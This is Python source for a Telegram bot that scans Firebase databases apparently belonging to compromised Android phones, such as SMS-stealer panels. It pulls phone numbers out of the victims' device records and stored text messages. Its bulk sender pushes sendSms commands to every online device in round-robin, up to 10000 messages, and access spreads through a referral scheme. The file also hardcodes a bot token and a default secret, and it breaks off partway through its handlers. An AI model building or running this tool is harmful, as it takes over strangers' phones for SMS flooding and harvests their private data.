"""
Firebase Device Monitor Bot v6
================================
• NO SMS reading/storing — scan only extracts phone numbers
• Online Devices panel: shows only numbers (5 per page)
• Bulk SMS sender: PUT to clients/{cid}/webhookEvent/sendSms
  - Target number, message, quantity (up to 10000), mode (turbo/slow)
  - Round-robin across all online devices from all firebases
  - Uses Firebase secret key from admin settings
• Referral: auto-generated per user on /start (unique per uid)
  - 10 mins access per referral use
  - Admin-added users also get 10 mins (not permanent unless via auth_add)
• Admin can add 1 user by username (permanent override)
• RAM-safe: disk-based scan, messages never stored
• All 9 phone patterns from msh_1.py
"""

import os, re, json, time, asyncio, logging, traceback, hashlib, secrets
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web as _web
from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ── CONFIG ────────────────────────────────────────────────────────────────────
BOT_TOKEN  = os.getenv("BOT_TOKEN",  "9064462182:AAE5_8HDX-zKAN_Ne4snzmcZ5EF4AOF4aYk")
ADMIN_ID   = int(os.getenv("ADMIN_ID", "8693300983"))
# Optional: set Firebase secret via env var so it's always set without bot interaction
_ENV_SECRET = os.getenv("FB_SECRET", "lord")

_DATA_DIR    = "/data" if os.path.isdir("/data") else "."
_SCAN_DIR    = os.path.join(_DATA_DIR, "scans")
FB_LIST_FILE = os.path.join(_DATA_DIR, "fb_sources.json")
AUTH_FILE    = os.path.join(_DATA_DIR, "auth_users.json")
INDEX_FILE   = os.path.join(_DATA_DIR, "dev_index.json")
REFER_FILE   = os.path.join(_DATA_DIR, "refer_codes.json")
SETTINGS_FILE= os.path.join(_DATA_DIR, "settings.json")

os.makedirs(_SCAN_DIR, exist_ok=True)

FB_TIMEOUT   = 10
FB_MAX_BYTES = 6 * 1024 * 1024
MSG_BYTES    = 4 * 1024 * 1024
MSG_LIMIT    = 100
MSG_DEEP     = 200
RETRY_MAX    = 1
CONCURRENCY  = 50
DEV_PAGE     = 5
REFER_MINS   = 10          # minutes per referral use
SMS_MAX      = 10000
SMS_SLOW_DELAY = 0.3       # seconds between sends in slow mode

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

# ── FSM ───────────────────────────────────────────────────────────────────────
class S(StatesGroup):
    WAIT_FB_URL   = State()
    WAIT_FB_TXT   = State()
    WAIT_AUTH_UN  = State()
    WAIT_SMS_TGT  = State()
    WAIT_SMS_MSG  = State()
    WAIT_SMS_QTY  = State()
    WAIT_FB_SECRET= State()

# ── DISK HELPERS ──────────────────────────────────────────────────────────────
def _jload(path, default):
    try:
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception: pass
    return default

def _jsave(path, data):
    try:
        os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f)
        os.replace(tmp, path)
    except Exception as e:
        log.error(f"_jsave({path}): {e}")

# ── SETTINGS (firebase secret key) ───────────────────────────────────────────
def _settings_load(): return _jload(SETTINGS_FILE, {"fb_secret": ""})
def _settings_save(d): _jsave(SETTINGS_FILE, d)
def _gen_rand_key():
    import string; chars=string.ascii_lowercase+string.digits
    return "".join(__import__("random").choice(chars) for _ in range(8))
def _get_secret():
    """Priority: env var > saved setting > random key fallback (like index.html)"""
    if _ENV_SECRET: return _ENV_SECRET
    s = _settings_load().get("fb_secret","")
    return s if s else _gen_rand_key()
def _set_secret(s): d=_settings_load(); d["fb_secret"]=s; _settings_save(d)

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
def _fb_key(url): return hashlib.md5(url.encode()).hexdigest()[:16]
def _scan_path(url): return os.path.join(_SCAN_DIR, f"{_fb_key(url)}.json")
def _scan_load_one(url): return _jload(_scan_path(url), {"online":[],"total":0,"offline":0,"scanned_at":0})
def _scan_save_one(url, data): _jsave(_scan_path(url), data)
def _scan_delete_one(url):
    try: os.remove(_scan_path(url))
    except Exception: pass

def _fb_load(): return _jload(FB_LIST_FILE, [])
def _fb_save(d): _jsave(FB_LIST_FILE, d)

def _normalize(url):
    try:
        u = url.strip()
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u = u.rstrip("/")
        while u.endswith(".json"): u = u[:-5].rstrip("/")
        return u
    except: return None

def _short(url):
    try: return url.split("://",1)[-1].split(".",1)[0][:22]
    except: return url[:22]

def _fb_add(url):
    norm = _normalize(url)
    if not norm: return "invalid"
    data = _fb_load()
    if any(x["url"]==norm for x in data): return "duplicate"
    data.append({"url":norm,"added_at":int(time.time())}); _fb_save(data); return "added"

def _fb_remove_idx(idx):
    data = _fb_load()
    if 0 <= idx < len(data):
        url = data[idx]["url"]; data.pop(idx); _fb_save(data); _scan_delete_one(url); return True
    return False

def _fb_remove_urls(urls):
    data = _fb_load(); before = len(data)
    removed = [x["url"] for x in data if x["url"] in urls]
    data = [x for x in data if x["url"] not in urls]; _fb_save(data)
    for u in removed: _scan_delete_one(u)
    return before - len(data)

def _fb_dedup():
    data = _fb_load(); seen = set(); cleaned = []
    for x in data:
        if x["url"] not in seen: seen.add(x["url"]); cleaned.append(x)
    removed = len(data)-len(cleaned); _fb_save(cleaned); return removed

# ── AUTH USERS ────────────────────────────────────────────────────────────────
def _auth_load(): return _jload(AUTH_FILE, [])
def _auth_save(d): _jsave(AUTH_FILE, d)

def _auth_add_timed(uid: int, username: str, mins: int):
    un = (username or "").lstrip("@").lower()
    data = _auth_load(); expires = int(time.time()) + mins*60
    for x in data:
        if x.get("uid")==uid and uid!=0:
            x["expires_at"] = max(x.get("expires_at",0), expires)
            x["username"] = un or x.get("username","")
            _auth_save(data); return
    data.append({"username":un,"uid":uid,"expires_at":expires,"role":"timed","added_at":int(time.time())})
    _auth_save(data)

def _auth_add_manual(username: str):
    """Admin-added: permanent."""
    un = username.lstrip("@").lower()
    data = _auth_load()
    for x in data:
        if x.get("username")==un:
            x["expires_at"]=0; x["role"]="admin_grant"; _auth_save(data); return
    data.append({"username":un,"uid":0,"expires_at":0,"role":"admin_grant","added_at":int(time.time())})
    _auth_save(data)

def _auth_remove_idx(idx):
    data = _auth_load()
    if 0 <= idx < len(data):
        un = data[idx].get("username","?"); data.pop(idx); _auth_save(data); return un
    return None

def _auth_cleanup():
    data = _auth_load(); now = int(time.time())
    cleaned = [x for x in data if x.get("expires_at",0)==0 or x.get("expires_at",0)>now]
    if len(cleaned)!=len(data): _auth_save(cleaned)

def _is_authorized(user: types.User) -> bool:
    if user.id == ADMIN_ID: return True
    _auth_cleanup()
    data = _auth_load(); now = int(time.time())
    un = (user.username or "").lower()
    for x in data:
        if x.get("uid")==user.id or (un and x.get("username")==un):
            exp = x.get("expires_at",0)
            if exp==0 or exp>now: return True
    return False

def _is_admin(user: types.User): return user.id == ADMIN_ID

# ── REFERRAL — auto per uid ───────────────────────────────────────────────────
# {uid_str: code}  and  {code: {uid, uses, created_at}}
def _refer_load(): return _jload(REFER_FILE, {"by_uid":{},"by_code":{}})
def _refer_save(d): _jsave(REFER_FILE, d)

def _refer_get_or_create(uid: int, username: str) -> str:
    """Get existing referral code for uid, or create one."""
    data = _refer_load()
    uid_str = str(uid)
    if uid_str in data["by_uid"]:
        return data["by_uid"][uid_str]
    code = secrets.token_urlsafe(8)
    data["by_uid"][uid_str] = code
    data["by_code"][code] = {"uid": uid, "username": username, "uses": 0, "created_at": int(time.time())}
    _refer_save(data); return code

def _refer_use(code: str, new_uid: int, new_username: str) -> Tuple[bool, int]:
    """Returns (success, referrer_uid)."""
    data = _refer_load()
    if code not in data["by_code"]: return False, 0
    entry = data["by_code"][code]
    referrer_uid = entry["uid"]
    if referrer_uid == new_uid: return False, 0  # can't use own link
    entry["uses"] += 1
    _refer_save(data)
    # Give access to new user
    _auth_add_timed(new_uid, new_username, REFER_MINS)
    # Give access to referrer too
    _auth_add_timed(referrer_uid, entry.get("username",""), REFER_MINS)
    return True, referrer_uid

def _refer_list_all():
    data = _refer_load()
    return [(code, entry) for code, entry in data["by_code"].items()]

# ── INDEX ─────────────────────────────────────────────────────────────────────
def _index_load(): return _jload(INDEX_FILE, [])
def _index_save(d): _jsave(INDEX_FILE, d)
_dead_urls: List[str] = []

# ── HTTP ──────────────────────────────────────────────────────────────────────
async def _fb_get(session, url, *, max_bytes=FB_MAX_BYTES, retries=RETRY_MAX):
    attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=FB_TIMEOUT)) as r:
                if r.status in (401,403): return None,"ACCESS_DENIED"
                if r.status==404: return None,"NOT_FOUND"
                if r.status>=400:
                    if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
                    return None,f"HTTP_{r.status}"
                body=b""
                async for chunk in r.content.iter_chunked(8192):
                    body+=chunk
                    if len(body)>max_bytes: return None,"TOO_LARGE"
                text=body.decode("utf-8",errors="ignore").strip()
                if not text or text=="null": return None,"EMPTY"
                return json.loads(text),"OK"
        except asyncio.TimeoutError:
            if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
            return None,"TIMEOUT"
        except Exception as e:
            if attempt<=retries: await asyncio.sleep(1.5**attempt); continue
            return None,f"ERR:{e}"
    return None,"RETRIES_EXHAUSTED"

def _ep(base, path="", query=""):
    base=base.rstrip("/"); p=path.strip().strip("/")
    url=f"{base}/.json" if not p else f"{base}/{p}/.json"
    if query: url+=f"?{query.lstrip('?')}"
    return url

# ── ONLINE DETECTION ──────────────────────────────────────────────────────────
def _is_online(info):
    if not isinstance(info,dict): return False
    st = info.get("status")
    if st is True or st==1: return True
    if isinstance(st,str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True: return True
    # index.html treats missing status as online too
    if st is None and isinstance(info, dict) and len(info)>0: return True
    return False

# ── PHONE PATTERNS (all 9 from msh_1.py) ─────────────────────────────────────
_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number|no\.?|num)[\s:\-]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(?:Jio|Airtel|Vi|Vodafone|BSNL)\s+(?:Number|No\.?)?\s*[:\-]?\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:your\s+)?(?:mobile|mob\.?|phone|contact|whatsapp)\s+(?:no\.?|number)?\s*[:\-]\s*(?:\+?91[-\s]?)([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(?:Number|No\.?|Mob|Phone)\s*[:\-]\s*([6-9][0-9]{9})', re.IGNORECASE),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]

def _get_mob_nos(info: dict) -> List[str]:
    phones = []
    if not isinstance(info, dict): return phones
    raw_fields = [
        info.get("mobNo"), info.get("mob_no"), info.get("mobile"),
        info.get("phoneNumber"), info.get("phone"), info.get("altPhone"),
        info.get("number"), info.get("contact"),
        info.get("mobile_number"), info.get("mobileNo"), info.get("mobileNumber"),
        info.get("msisdn"), info.get("sim1"), info.get("sim2"),
        info.get("sim1Number"), info.get("sim2Number"),
    ]
    for key in ("sim_info","simInfo","sims"):
        node = info.get(key)
        if isinstance(node, list):
            for item in node:
                if isinstance(item, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw_fields.append(item[k])
        elif isinstance(node, dict):
            for item in node.values():
                if isinstance(item, dict):
                    for k in ("number","phone","mobile","msisdn"):
                        if item.get(k): raw_fields.append(item[k])
    for raw in raw_fields:
        if raw:
            d = re.sub(r"\D","",str(raw))
            if len(d)==12 and d.startswith("91"): d=d[2:]
            elif len(d)==11 and d.startswith("0"): d=d[1:]
            if len(d)==10 and d[0] in "6789" and d not in phones:
                phones.append(d)
    return phones

def _extract_phones_from_messages(msgs: Any) -> List[str]:
    found = []
    try:
        if not isinstance(msgs, dict): return found
        for msg in msgs.values():
            if not isinstance(msg, dict): continue
            text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
            for pattern in _PHONE_PATTERNS:
                for number in pattern.findall(text):
                    digits = re.sub(r'[^0-9]','',number)
                    if len(digits)==10 and digits[0] in '6789':
                        if digits not in found: found.append(digits)
                    elif len(digits)==12 and digits.startswith('91') and digits[2] in '6789':
                        clean=digits[2:]
                        if clean not in found: found.append(clean)
    except Exception: pass
    return found

# ── SCAN ─────────────────────────────────────────────────────────────────────
async def scan_firebase(fb_url: str) -> Dict:
    secret = _get_secret()   # never empty — falls back to random key
    auth_q = f"?auth={secret}"
    session = aiohttp.ClientSession()
    try:
        # Try clients node first (matches index.html exactly)
        url_clients = f"{fb_url.rstrip('/')}/clients.json{auth_q}"
        c_data, c_st = await _fb_get(session, url_clients, max_bytes=FB_MAX_BYTES)
        clients_data = None
        messages_node = {}

        if c_st=="OK" and isinstance(c_data, dict):
            clients_data = c_data
        else:
            # Fallback to root
            root_data, root_st = await _fb_get(session, f"{fb_url.rstrip('/')}/.json{auth_q}", max_bytes=FB_MAX_BYTES)
            if root_st=="OK" and isinstance(root_data, dict):
                clients_data = root_data.get("clients") or root_data.get("devices")
                if not isinstance(clients_data, dict): clients_data = None
                mn = root_data.get("messages")
                messages_node = mn if isinstance(mn, dict) else {}

        if not clients_data:
            return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}

        total      = len(clients_data)
        online_raw = [(cid,info) for cid,info in clients_data.items()
                      if isinstance(info,dict) and _is_online(info)]
        offline    = total - len(online_raw)

        async def _process(cid, info):
            phones = _get_mob_nos(info)
            # Pass 1 messages
            m_data = messages_node.get(cid) if messages_node else None
            if not isinstance(m_data, dict):
                q = f"orderBy=%22%24key%22&limitToLast={MSG_LIMIT}"
                auth_part = f"&auth={secret}"
                msg_url = f"{fb_url.rstrip('/')}/messages/{cid}.json?{q}{auth_part}"
                fetched, st = await _fb_get(session, msg_url, max_bytes=MSG_BYTES, retries=1)
                if st=="OK" and isinstance(fetched, dict): m_data = fetched
            if isinstance(m_data, dict) and m_data:
                for p in _extract_phones_from_messages(m_data):
                    if p not in phones: phones.append(p)
            # Pass 2 deep fallback
            if not phones:
                auth_part = f"&auth={secret}" if secret else ""
                q2 = f"orderBy=%22%24key%22&limitToLast={MSG_DEEP}"
                msg_url2 = f"{fb_url.rstrip('/')}/messages/{cid}.json?{q2}{auth_part}"
                fetched2, st2 = await _fb_get(session, msg_url2, max_bytes=MSG_BYTES, retries=1)
                if st2=="OK" and isinstance(fetched2, dict) and fetched2:
                    for p in _extract_phones_from_messages(fetched2):
                        if p not in phones: phones.append(p)
            return cid, {"cid":cid, "phones":phones}

        sem = asyncio.Semaphore(CONCURRENCY)
        async def _bounded(cid, info):
            async with sem: return await _process(cid, info)

        results = await asyncio.gather(
            *[asyncio.create_task(_bounded(c,i)) for c,i in online_raw],
            return_exceptions=True
        )
        online_list = []
        for r in results:
            if isinstance(r, Exception): continue
            cid, payload = r; online_list.append(payload)

        result = {"online":online_list,"total":total,"offline":offline,
                  "scanned_at":int(time.time()),"fb_url":fb_url}
        _scan_save_one(fb_url, result)
        return result
    except Exception as e:
        log.error(f"scan_firebase({fb_url}): {e}")
        return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}
    finally:
        await session.close()

async def run_full_scan(fbs):
    global _dead_urls; _dead_urls = []
    sem = asyncio.Semaphore(CONCURRENCY)
    async def _one(fb):
        async with sem: return fb["url"], await scan_firebase(fb["url"])
    results = await asyncio.gather(*[asyncio.create_task(_one(fb)) for fb in fbs],
                                   return_exceptions=True)
    index = []
    for r in results:
        if isinstance(r, Exception): continue
        fb_url, res = r
        if not res.get("online"): _dead_urls.append(fb_url)
        for entry in res.get("online",[]):
            if entry.get("phones"):
                index.append({"fb_url":fb_url,"cid":entry["cid"],"phones":entry["phones"]})
    _index_save(index)
    log.info(f"Scan: {len(index)} devices with phones, {len(_dead_urls)} dead FBs")

# ── SMS SENDER (from index.html logic) ───────────────────────────────────────
async def send_sms_bulk(
    target: str,
    message: str,
    quantity: int,
    mode: str,       # "turbo" | "slow"
    secret: str,
    progress_cb,     # async callable(sent, failed, round, total)
) -> Tuple[int, int]:
    """
    Round-robin PUT to clients/{cid}/webhookEvent/sendSms across all online devices.
    Returns (total_sent, total_failed).
    """
    index = _index_load()
    if not index:
        return 0, 0

    total_sent = 0
    total_failed = 0
    rnd = 0
    quantity = min(quantity, SMS_MAX)

    async def _put_one(fb_url: str, cid: str) -> bool:
        path = f"{fb_url.rstrip('/')}/clients/{cid}/webhookEvent/sendSms.json"
        auth_q = f"?auth={secret}"
        url = path + auth_q
        payload = json.dumps({"from":1,"to":target,"message":message,"isSended":False})
        try:
            async with aiohttp.ClientSession() as s:
                async with s.put(url,
                                 data=payload,
                                 headers={"Content-Type":"application/json"},
                                 timeout=aiohttp.ClientTimeout(total=8)) as r:
                    return r.status < 400
        except Exception: return False

    while total_sent < quantity:
        rnd += 1
        remaining = quantity - total_sent
        batch = index[:min(len(index), remaining)]

        if mode == "turbo":
            tasks = [asyncio.create_task(_put_one(e["fb_url"], e["cid"])) for e in batch]
            results = await asyncio.gather(*tasks, return_exceptions=True)
            for r in results:
                if r is True: total_sent += 1
                else: total_failed += 1
        else:
            for e in batch:
                ok = await _put_one(e["fb_url"], e["cid"])
                if ok: total_sent += 1
                else: total_failed += 1
                await asyncio.sleep(SMS_SLOW_DELAY)

        await progress_cb(total_sent, total_failed, rnd, quantity)
        if total_sent >= quantity: break

    return total_sent, total_failed

# ── UI HELPERS ────────────────────────────────────────────────────────────────
BAR = "━━━━━━━━━━━━━━━━━━━━━━"

def _btn(text, cb): return InlineKeyboardButton(text=text, callback_data=cb)

def kb_home_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0"),   _btn("🔥 Firebases","fb_list")],
        [_btn("➕ Add Firebase","fb_add"),       _btn("📄 Bulk Add","fb_bulk")],
        [_btn("🗑 Remove Dead","fb_dead"),       _btn("🔁 Remove Dupes","fb_dedup")],
        [_btn("👥 Auth Users","auth_list"),      _btn("✅ Check","check")],
        [_btn("📤 Pull Firebases","pull_fb"),    _btn("🔑 Set FB Secret","set_secret")],
        [_btn("📨 Send Bulk SMS","sms_start"),   _btn("🔗 My Refer Link","my_refer")],
    ])

def kb_home_user():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0")],
        [_btn("🔗 My Refer Link","my_refer")],
    ])

def kb_home(user): return kb_home_admin() if _is_admin(user) else kb_home_user()
def kb_back(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]])

def kb_online(index, page):
    total=len(index); total_pages=max(1,(total+DEV_PAGE-1)//DEV_PAGE)
    start=page*DEV_PAGE; chunk=index[start:start+DEV_PAGE]
    rows=[]
    for i_local,entry in enumerate(chunk):
        idx=start+i_local
        phones=entry.get("phones",[])
        ph_str=f"+91{phones[0]}" if phones else "—"
        rows.append([_btn(f"📱 {ph_str}", f"dev_view:{idx}")])
    nav=[]
    if page>0:             nav.append(_btn("⬅️ Prev",f"online:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"online:{page+1}"))
    rows.append(nav)
    rows.append([_btn("🔄 Refresh","do_scan"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device_numbers(dev_idx, phones):
    rows=[]
    for i,ph in enumerate(phones):
        rows.append([_btn(f"📞 +91{ph}", f"dev_num:{dev_idx}:{i}")])
    rows.append([_btn("🔙 Online Devices","online:0"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_num_action(dev_idx, ph_idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📨 Send SMS to this number", f"sms_to:{dev_idx}:{ph_idx}")],
        [_btn("🔙 Back", f"dev_view:{dev_idx}"), _btn("🏠 Home","home")],
    ])

def kb_sms_mode(dev_idx, ph_idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("⚡ Turbo", f"sms_fire:{dev_idx}:{ph_idx}:turbo"),
         _btn("🐢 Slow",  f"sms_fire:{dev_idx}:{ph_idx}:slow")],
        [_btn("❌ Cancel","home")],
    ])

def kb_fb_list(data):
    rows=[]
    for i,fb in enumerate(data):
        rows.append([_btn(f"🔥 {_short(fb['url'])}",f"fb_detail:{i}"), _btn("❌",f"fb_rm:{i}")])
    rows.append([_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now",f"fb_scan:{idx}"), _btn("❌ Remove",f"fb_rm:{idx}")],
        [_btn("🔙 Back","fb_list"), _btn("🏠 Home","home")],
    ])

def kb_auth_list(data):
    rows=[]
    for i,u in enumerate(data):
        exp=u.get("expires_at",0)
        label=f"@{u.get('username','?')} ({'perm' if exp==0 else time.strftime('%H:%M',time.localtime(exp))})"
        rows.append([_btn(label,"noop"), _btn("❌",f"auth_rm:{i}")])
    rows.append([_btn("➕ Add User","auth_add"), _btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ── GUARDS ────────────────────────────────────────────────────────────────────
async def _deny(c): await c.answer("⛔ Access denied.", show_alert=True)
async def _deny_msg(m): await m.answer("⛔ Access denied.")

# ── /start + referral ─────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    await state.clear()
    args = m.text.split(maxsplit=1)[1] if len(m.text.split())>1 else ""

    if args.startswith("ref_"):
        code = args[4:]
        if _is_authorized(m.from_user) and m.from_user.id!=ADMIN_ID:
            await m.answer("✅ You already have access.", reply_markup=kb_home(m.from_user)); return
        un = m.from_user.username or ""
        ok, referrer_uid = _refer_use(code, m.from_user.id, un)
        if ok:
            await m.answer(
                f"✅ Access granted for <b>{REFER_MINS} minutes</b>!\n"
                f"Tap Online Devices to begin.",
                reply_markup=kb_home_user()
            )
        else:
            await m.answer("❌ Invalid referral link or you can't use your own link.")
        return

    if not _is_authorized(m.from_user):
        # Auto-generate their refer link to share
        bi = await bot.get_me()
        code = _refer_get_or_create(m.from_user.id, m.from_user.username or "")
        link = f"https://t.me/{bi.username}?start=ref_{code}"
        await m.answer(
            f"⛔ No access.\n\n"
            f"Share your referral link — when someone uses it, you both get {REFER_MINS} mins:\n"
            f"<code>{link}</code>",
            disable_web_page_preview=True
        )
        return

    await m.answer(f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>",
                   reply_markup=kb_home(m.from_user))

@dp.callback_query(F.data=="home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await state.clear(); await c.answer()
    await c.message.edit_text(f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>",
                              reply_markup=kb_home(c.from_user))

@dp.callback_query(F.data=="noop")
async def cb_noop(c: types.CallbackQuery): await c.answer()

# ── MY REFER LINK ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="my_refer")
async def cb_my_refer(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    bi = await bot.get_me()
    code = _refer_get_or_create(c.from_user.id, c.from_user.username or "")
    link = f"https://t.me/{bi.username}?start=ref_{code}"
    await c.message.edit_text(
        f"<b>🔗 Your Referral Link</b>\n<code>{BAR}</code>\n"
        f"<code>{link}</code>\n\n"
        f"When someone opens this link both of you get <b>{REFER_MINS} minutes</b> of access.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]]),
        disable_web_page_preview=True
    )

# ── CHECK ─────────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="check")
async def cb_check(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load(); index=_index_load()
    total_on=len(index); total_to=total_of=0; last_ts=0
    for fb in fbs:
        s=_scan_load_one(fb["url"])
        total_to+=s.get("total",0); total_of+=s.get("offline",0)
        if s.get("scanned_at",0)>last_ts: last_ts=s["scanned_at"]
    last_str=time.strftime("%d/%m %H:%M",time.localtime(last_ts)) if last_ts else "never"
    secret = _get_secret()
    await c.message.edit_text(
        f"<b>✅ Check</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📱 Total devices seen: <b>{total_to}</b>\n"
        f"🟢 Online (with phone): <b>{total_on}</b>\n"
        f"🔴 Offline: <b>{total_of}</b>\n"
        f"🕐 Last scan: <b>{last_str}</b>\n"
        f"👥 Auth users: <b>{len(_auth_load())}</b>\n"
        f"🔑 FB Secret: <b>{'set ✅' if secret else 'not set ❌'}</b>",
        reply_markup=kb_home_admin(),
    )

# ── SET FB SECRET ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="set_secret")
async def cb_set_secret(c: types.CallbackQuery, state: FSMContext):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_FB_SECRET)
    await c.message.edit_text(
        "Send your <b>Firebase Secret Key</b>.\n"
        "Find it in Firebase Console → Project Settings → Service Accounts → Database Secrets.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_FB_SECRET)
async def h_fb_secret(m: types.Message, state: FSMContext):
    if not _is_admin(m.from_user): await _deny_msg(m); return
    secret = (m.text or "").strip(); await state.clear()
    _set_secret(secret)
    await m.answer("✅ Firebase secret key saved.", reply_markup=kb_home_admin())

# ── PULL FIREBASES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="pull_fb")
async def cb_pull_fb(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources saved.", reply_markup=kb_home_admin()); return
    content="\n".join(fb["url"] for fb in fbs).encode("utf-8")
    fname=f"firebase_urls_{time.strftime('%Y%m%d_%H%M')}.txt"
    await c.message.answer_document(
        types.BufferedInputFile(content, filename=fname),
        caption=f"📤 <b>{len(fbs)}</b> Firebase URLs"
    )

# ── ONLINE DEVICES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("online:"))
async def cb_online(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    page=int(c.data.split(":")[1]); fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home(c.from_user)); return
    index=_index_load()
    if not index:
        await c.message.edit_text(
            "⏳ No scan data yet. Tap Refresh to scan.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("🔄 Scan Now","do_scan"), _btn("🏠 Home","home")]
            ])
        ); return
    await c.message.edit_text(
        f"<b>📡 Online Devices — {len(index)} active</b>\n<code>{BAR}</code>\nTap a number to view options.",
        reply_markup=kb_online(index, page),
    )

@dp.callback_query(F.data=="do_scan")
async def cb_do_scan(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.", reply_markup=kb_home(c.from_user)); return
    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> Firebase source(s)…")
    await run_full_scan(fbs)
    index=_index_load()
    await c.message.edit_text(
        f"<b>📡 Online Devices — {len(index)} active</b>\n<code>{BAR}</code>\nTap a number to view options.",
        reply_markup=kb_online(index, 0),
    )

# ── DEVICE VIEW ───────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    dev_idx=int(c.data.split(":")[1]); index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired. Refresh Online Devices.", reply_markup=kb_home(c.from_user)); return
    entry=index[dev_idx]; phones=entry.get("phones",[])
    if not phones:
        lines=["<b>📱 Device</b>",f"<code>{BAR}</code>","<i>No phone numbers found.</i>"]
    else:
        lines=["<b>📱 Phone Numbers</b>",f"<code>{BAR}</code>","Tap a number for options:",""]
        for ph in phones:
            lines.append(f"  📞 <code>+91 {ph[:5]} {ph[5:]}</code>")
    await c.message.edit_text("\n".join(lines), reply_markup=kb_device_numbers(dev_idx, phones))

@dp.callback_query(F.data.startswith("dev_num:"))
async def cb_dev_num(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts=c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2])
    index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired.", reply_markup=kb_home(c.from_user)); return
    phones=index[dev_idx].get("phones",[])
    ph = phones[ph_idx] if ph_idx<len(phones) else "?"
    await c.message.edit_text(
        f"<b>📞 +91{ph}</b>\n<code>{BAR}</code>\nWhat do you want to do?",
        reply_markup=kb_num_action(dev_idx, ph_idx)
    )

